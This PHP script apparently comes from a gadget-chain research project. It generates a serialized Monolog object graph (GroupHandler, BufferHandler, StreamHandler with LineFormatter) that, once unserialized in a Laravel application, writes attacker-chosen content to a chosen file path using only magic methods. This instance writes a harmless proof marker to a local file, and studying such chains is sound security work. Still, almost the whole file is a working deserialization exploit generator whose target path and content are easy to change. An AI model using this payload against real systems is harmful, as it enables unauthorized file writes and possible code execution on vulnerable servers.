<?php
/**
 * PHP deserialization-chain payload generator
 * project: laravel  chain: fw-1
 * chain: Strict gadget-chain test for fw-1 (FW). Uses only strict_unserialize.php; after unserialize() no application method is called - only PHP magic methods. set -u cd "$(dirname "$0")/../.." export PATH=/data/phpggc-hunt/bin:
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-1.php > payload.ser
 */

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class GroupHandler {
    public $handlers;
    public $bubble;
    public $processors;
}

#[\AllowDynamicProperties]
class BufferHandler {
    public $level;
    public $bubble;
    public $handler;
    public $bufferSize;
    public $bufferLimit;
    public $flushOnOverflow;
    public $buffer;
    public $initialized;
    public $processors;
}

#[\AllowDynamicProperties]
class StreamHandler {
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
    public $streamChunkSize;
    public $stream;
    public $url;
    public $errorMessage;
    public $filePermission;
    public $useLocking;
    public $fileOpenMode;
    public $dirCreated;
    public $retrying;
    public $inodeUrl;
}
}

namespace Monolog\Formatter {
#[\AllowDynamicProperties]
class LineFormatter {
    public $dateFormat;
    public $maxNormalizeDepth;
    public $maxNormalizeItemCount;
    public $maxTraceLength;
    public $jsonEncodeOptions;
    public $basePath;
    public $format;
    public $allowInlineLineBreaks;
    public $ignoreEmptyContextAndExtra;
    public $includeStacktraces;
    public $maxLevelNameLength;
    public $indentStacktraces;
    public $stacktracesParser;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class LogRecord {
    public $datetime;
    public $channel;
    public $level;
    public $message;
    public $context;
    public $extra;
    public $formatted;
}

enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug;
}
}

namespace {
define('HUNT_ENUM_DEDUP', true);  // this chain: enums deduped by value (r:n)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laravel/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Monolog\\Handler\\GroupHandler'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00handlers", "\x00*\x00bubble", "\x00*\x00processors"];
$v3 = (new \ReflectionClass('Monolog\\Handler\\BufferHandler'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00*\x00level", "\x00*\x00bubble", "\x00*\x00handler", "\x00*\x00bufferSize", "\x00*\x00bufferLimit", "\x00*\x00flushOnOverflow", "\x00*\x00buffer", "\x00*\x00initialized", "\x00*\x00processors"];
$v4 = enum_of(\Monolog\Level::Debug);
setp($v3, "level", $v4);
setp($v3, "bubble", true);
$v6 = (new \ReflectionClass('Monolog\\Handler\\StreamHandler'))->newInstanceWithoutConstructor();
$v6->__props = ["\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter", "\x00*\x00streamChunkSize", "\x00*\x00stream", "\x00*\x00url", "\x00Monolog\\Handler\\StreamHandler\x00errorMessage", "\x00*\x00filePermission", "\x00*\x00useLocking", "\x00*\x00fileOpenMode", "\x00Monolog\\Handler\\StreamHandler\x00dirCreated", "\x00Monolog\\Handler\\StreamHandler\x00retrying", "\x00Monolog\\Handler\\StreamHandler\x00inodeUrl"];
setp($v6, "level", $v4);
setp($v6, "bubble", true);
setp($v6, "processors", []);
$v10 = (new \ReflectionClass('Monolog\\Formatter\\LineFormatter'))->newInstanceWithoutConstructor();
$v10->__props = ["\x00*\x00dateFormat", "\x00*\x00maxNormalizeDepth", "\x00*\x00maxNormalizeItemCount", "\x00*\x00maxTraceLength", "\x00Monolog\\Formatter\\NormalizerFormatter\x00jsonEncodeOptions", "\x00*\x00basePath", "\x00*\x00format", "\x00*\x00allowInlineLineBreaks", "\x00*\x00ignoreEmptyContextAndExtra", "\x00*\x00includeStacktraces", "\x00*\x00maxLevelNameLength", "\x00*\x00indentStacktraces", "\x00*\x00stacktracesParser"];
setp($v10, "dateFormat", "Y-m-d\\TH:i:sP");
setp($v10, "maxNormalizeDepth", 9);
setp($v10, "maxNormalizeItemCount", 1000);
setp($v10, "maxTraceLength", null);
setp($v10, "jsonEncodeOptions", 2099008);
setp($v10, "basePath", "");
setp($v10, "format", "[%datetime%] %channel%.%level_name%: %message% %context% %extra%\x0A");
setp($v10, "allowInlineLineBreaks", false);
setp($v10, "ignoreEmptyContextAndExtra", false);
setp($v10, "includeStacktraces", false);
setp($v10, "maxLevelNameLength", null);
setp($v10, "indentStacktraces", "");
setp($v10, "stacktracesParser", null);
setp($v6, "formatter", $v10);
setp($v6, "streamChunkSize", 13421772);
setp($v6, "stream", null);
setp($v6, "url", "/data/phpggc-hunt/projects/laravel/exh/gen/../work/fw-1-proof.txt");
setp($v6, "errorMessage", null);
setp($v6, "filePermission", null);
setp($v6, "useLocking", false);
setp($v6, "fileOpenMode", "a");
setp($v6, "dirCreated", null);
setp($v6, "retrying", false);
setp($v6, "inodeUrl", 1995629924);
setp($v3, "handler", $v6);
setp($v3, "bufferSize", 1);
setp($v3, "bufferLimit", 0);
setp($v3, "flushOnOverflow", false);
$v38 = (new \ReflectionClass('Monolog\\LogRecord'))->newInstanceWithoutConstructor();
$v38->__props = ["datetime", "channel", "level", "message", "context", "extra", "formatted"];
$v39 = new DT("O:17:\"DateTimeImmutable\":3:{s:4:\"date\";s:26:\"2026-11-13 03:43:12.928794\";s:13:\"timezone_type\";i:3;s:8:\"timezone\";s:3:\"UTC\";}");
setp($v38, "datetime", $v39);
setp($v38, "channel", "ch");
setp($v38, "level", enum_of(\Monolog\Level::Debug));
setp($v38, "message", "HUNT_FW_laravel_13_42_0_fw1 monolog fwrite");
setp($v38, "context", []);
setp($v38, "extra", []);
setp($v38, "formatted", null);
setp($v3, "buffer", [0 => $v38]);
setp($v3, "initialized", false);
setp($v3, "processors", []);
setp($v1, "handlers", [0 => $v3]);
setp($v1, "bubble", true);
setp($v1, "processors", []);

echo hunt_ws($v1);
}
